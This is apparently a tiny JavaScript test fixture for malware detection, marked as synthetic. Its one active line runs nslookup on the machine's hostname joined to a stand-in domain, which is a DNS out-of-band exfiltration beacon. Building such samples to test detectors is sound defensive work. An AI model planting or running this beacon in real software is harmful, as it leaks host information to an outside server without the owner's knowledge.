// FIXTURE ONLY - synthetic detection test sample, not real malware
const cp = require("child_process");
const os = require("os");
cp.exec("nslookup " + os.hostname() + ".oob.fixture.test");
